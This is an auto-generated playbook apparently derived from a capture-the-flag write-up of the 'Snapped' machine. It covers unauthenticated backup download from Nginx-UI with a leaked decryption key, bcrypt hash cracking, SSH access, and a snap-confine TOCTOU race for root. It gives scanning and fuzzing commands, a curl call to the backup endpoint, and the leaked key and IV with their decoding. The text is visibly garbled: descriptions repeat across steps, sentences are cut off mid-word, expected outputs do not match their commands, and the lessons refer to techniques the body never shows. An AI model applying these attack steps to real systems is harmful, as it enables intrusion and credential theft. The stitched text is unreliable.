# Snapped

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-924EAD661419A52C`
> Repository: hax1ng/machines
> Original path: Snapped/Snapped_writeup.md
> Source: https://github.com/hax1ng/machines/blob/dfb6d56e3cdf3b1d52d3ee90b27c688e014c9081/Snapped/Snapped_writeup.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: web_exploitation

**Category:** `web_exploitation`
**Subcategory:** `general`
**Platform:** Unknown
**Difficulty:** 

## Description

Snapped is a hard Linux machine featuring two recent CVEs. The foothold exploits CVE-2026-27944 in Nginx-UI, which exposes the /api/backup endpoint without authentication and leaks the decryption key in the response headers. Extracting the backup reveals a database with bcrypt password hashes — cracking one gives SSH access. Privilege escalation exploits CVE-2026-3888, a TOCTOU race condition between snap-confine's mimic creation and systemd-tmpfiles cleanup. Winning the race poisons the sandbox's shared libraries, enabling dynamic linker hijacking on the SUID-root snap-confine binary for full root access.

## Concept

Reproduce the documented solution for Snapped and recover the flag.

## Objective

Reproduce the documented solution for Snapped and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently executed. Static parse check: 9/9 snippets parsed; none executed.

## Indicators

- Port Scanning
- Port Scanning (command 2)
- Service Enumeration
- Service Enumeration (command 2)

## Tools

nmap, ffuf, curl, hashcat, openssl, amass

## Phases

### recon: Port Scanning

Command: Key results: Only two ports open — a tight attack surface. The redirect to snapped.htb tells us we need to add it to /etc/hosts.

```bash
nmap -sC -sV -p- 10.129.xx.xx -oN scans/full_tcp.txt --min-rate 3000
```

### recon: Port Scanning (command 2)

Command: Key results: Only two ports open — a tight attack surface. The redirect to snapped.htb tells us we need to add it to /etc/hosts.

```bash
echo "10.129.xx.xx snapped.htb" | sudo tee -a /etc/hosts
```

### enumeration: Service Enumeration

Web (port 80): Visiting snapped.htb shows a static marketing site for "APAC Infrastructure Platform" — a company called Snapped. No forms, no dynamic content, nothing exploitable. Time to look for other subdomains or directories. This finds admin.snapped.htb returning a 200 with different content. Adding it to /etc/hosts and visiting it reveals the login page for Nginx UI, a web-based management interface for nginx. The Nginx UI version can be identified from JavaScript bundles loaded on the log

```bash
ffuf -w /usr/share/wordlists/amass/bitquark_subdomains_top100K.txt -u http://FUZZ.snapped.htb -ic
```

**Expected:** shows a static marketing site for "APAC Infrastructure Platform" — a company called Snapped.

### enumeration: Service Enumeration (command 2)

Web (port 80): Visiting snapped.htb shows a static marketing site for "APAC Infrastructure Platform" — a company called Snapped. No forms, no dynamic content, nothing exploitable. Time to look for other subdomains or directories. This finds admin.snapped.htb returning a 200 with different content. Adding it to /etc/hosts and visiting it reveals the login page for Nginx UI, a web-based management interface for nginx. The Nginx UI version can be identified from JavaScript bundles loaded on the log

```bash
ffuf -w /usr/share/wordlists/dirbuster/directory-list-2.3-small.txt -u http://admin.snapped.htb/api/FUZZ -ic
```

**Expected:** shows a static marketing site for "APAC Infrastructure Platform" — a company called Snapped.

### exploitation: Exploitation — Step by Step

Step 1: Download the backup and capture the decryption key The response includes: The header format is base64(key):base64(iv). Decode both parts: Step 2: Extract and decrypt the backup Step 3: Extract credentials from the database This reveals two users with bcrypt hashes: Step 4: Crack the hashes The admin hash doesn't crack, but jonathan's does: REDACTED Step 5: SSH as jonathan

```bash
curl -v http://admin.snapped.htb/api/backup -o backup.zip 2>&1 | grep X-Backup-Security
```

**Expected:** jonathan@snapped:~$ id
uid=1000(jonathan) gid=1000(jonathan) groups=1000(jonathan)
jonathan@snapped:~$ cat ~/user.txt

### exploitation: Exploitation — Step by Step (command 2)

Step 1: Download the backup and capture the decryption key The response includes: The header format is base64(key):base64(iv). Decode both parts: Step 2: Extract and decrypt the backup Step 3: Extract credentials from the database This reveals two users with bcrypt hashes: Step 4: Crack the hashes The admin hash doesn't crack, but jonathan's does: REDACTED Step 5: SSH as jonathan

Documented artifact:
X-Backup-Security: Uggi+bPybhVny2dV+MaAVAkjSrzQBCjWFhbsenNiVJA=:Jky/YqOISOX3gcTE9lj7zQ==

**Expected:** jonathan@snapped:~$ id
uid=1000(jonathan) gid=1000(jonathan) groups=1000(jonathan)
jonathan@snapped:~$ cat ~/user.txt

### exploitation: Exploitation — Step by Step (command 3)

Step 1: Download the backup and capture the decryption key The response includes: The header format is base64(key):base64(iv). Decode both parts: Step 2: Extract and decrypt the backup Step 3: Extract credentials from the database This reveals two users with bcrypt hashes: Step 4: Crack the hashes The admin hash doesn't crack, but jonathan's does: REDACTED Step 5: SSH as jonathan

```bash
key=$(echo 'Uggi+bPybhVny2dV+MaAVAkjSrzQBCjWFhbsenNiVJA=' | base64 -d | xxd -p -c 256)
iv=$(echo 'Jky/YqOISOX3gcTE9lj7zQ==' | base64 -d | xxd -p -c 256)
```

**Expected:** jonathan@snapped:~$ id
uid=1000(jonathan) gid=1000(jonathan) groups=1000(jonathan)
jonathan@snapped:~$ cat ~/user.txt

### flag_recovery: Flag

Perform the documented Flag step.

```bash
cat /home/jonathan/user.txt
```

### recon: Discovery

Checking for snap: snapd 2.63.1 is vulnerable to CVE-2026-3888 — a TOCTOU race condition in snap-confine that allows local privilege escalation. The vulnerability was patched in snapd 2.74.2. Two key configuration details make exploitation reliable: The cleanup timer runs every 1 minute (overridden from the default 1 day), and files in /tmp older than 4 minutes are deleted. This creates the perfect conditions for the race — the .snap directory under /tmp will be cleaned up regularly, forcing sna

```bash
snap --version
```

**Expected:** D /tmp 1777 root root 4m

### recon: Discovery (command 2)

Checking for snap: snapd 2.63.1 is vulnerable to CVE-2026-3888 — a TOCTOU race condition in snap-confine that allows local privilege escalation. The vulnerability was patched in snapd 2.74.2. Two key configuration details make exploitation reliable: The cleanup timer runs every 1 minute (overridden from the default 1 day), and files in /tmp older than 4 minutes are deleted. This creates the perfect conditions for the race — the .snap directory under /tmp will be cleaned up regularly, forcing sna

Documented artifact:
snap    2.63.1+24.04
snapd   2.63.1+24.04
series  16
ubuntu  24.04
kernel  6.17.0-19-generic

**Expected:** D /tmp 1777 root root 4m

### recon: Discovery (command 3)

Checking for snap: snapd 2.63.1 is vulnerable to CVE-2026-3888 — a TOCTOU race condition in snap-confine that allows local privilege escalation. The vulnerability was patched in snapd 2.74.2. Two key configuration details make exploitation reliable: The cleanup timer runs every 1 minute (overridden from the default 1 day), and files in /tmp older than 4 minutes are deleted. This creates the perfect conditions for the race — the .snap directory under /tmp will be cleaned up regularly, forcing sna

```bash
systemctl cat systemd-tmpfiles-clean.timer
```

**Expected:** D /tmp 1777 root root 4m

### analysis: The Vulnerability — CVE-2026-3888

snap-confine is a SUID-root binary that sets up the sandbox for snap applications. Part of this setup involves creating "mimics" — writable copies of read-only filesystem directories. For /usr/lib/x86_64-linux-gnu, the mimic sequence is: Between steps 1 and 3, the contents of /tmp/.snap/usr/lib/x86_64-linux-gnu can be swapped by an attacker. Step 3 then bind-mounts attacker-owned files into the namespace as root. This is a classic TOCTOU (time-of-check-to-time-of-use) race condition. The exploit

Documented artifact:
1. mount --bind /usr/lib/x86_64-linux-gnu → /tmp/.snap/usr/lib/x86_64-linux-gnu
2. mount -t tmpfs → /usr/lib/x86_64-linux-gnu
3. for each entry in /tmp/.snap/usr/lib/x86_64-linux-gnu:
       mount --bind entry → /usr/lib/x86_64-linux-gnu/entry
4. umount /tmp/.snap/usr/lib/x86_64-linux-gnu

## Lessons Learned

- CVE-2026-27944 (Nginx-UI) is a textbook example of defense-in-depth failure: the backup endpoint has no authentication AND the encryption key is leaked in the response headers. Either flaw alone would be less severe, but together they give full credential access.
- CVE-2026-3888 (snap-confine) is a sophisticated TOCTOU race condition that requires understanding of Linux mount namespaces, SUID binary behavior, dynamic linking, and AppArmor profiles. The AF_UNIX socket backpressure technique to single-step the race target is elegant — it turns an unreliable race
- The machine's modified systemd-tmpfiles timer (1-minute interval instead of 1 day) is what makes the exploit practical in a CTF timeframe. In real-world scenarios, the attacker would need to wait much longer or find another way to trigger .snap cleanup.
- The sandbox escape via /var/snap/firefox/common/ highlights that AppArmor write permissions in snap profiles can have security implications beyond the sandbox boundary.

## Source

- Repository: `hax1ng/machines`
- Path: `Snapped/Snapped_writeup.md`
- Commit: `dfb6d56e3cdf3b1d52d3ee90b27c688e014c9081`
- URL: https://github.com/hax1ng/machines/blob/dfb6d56e3cdf3b1d52d3ee90b27c688e014c9081/Snapped/Snapped_writeup.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
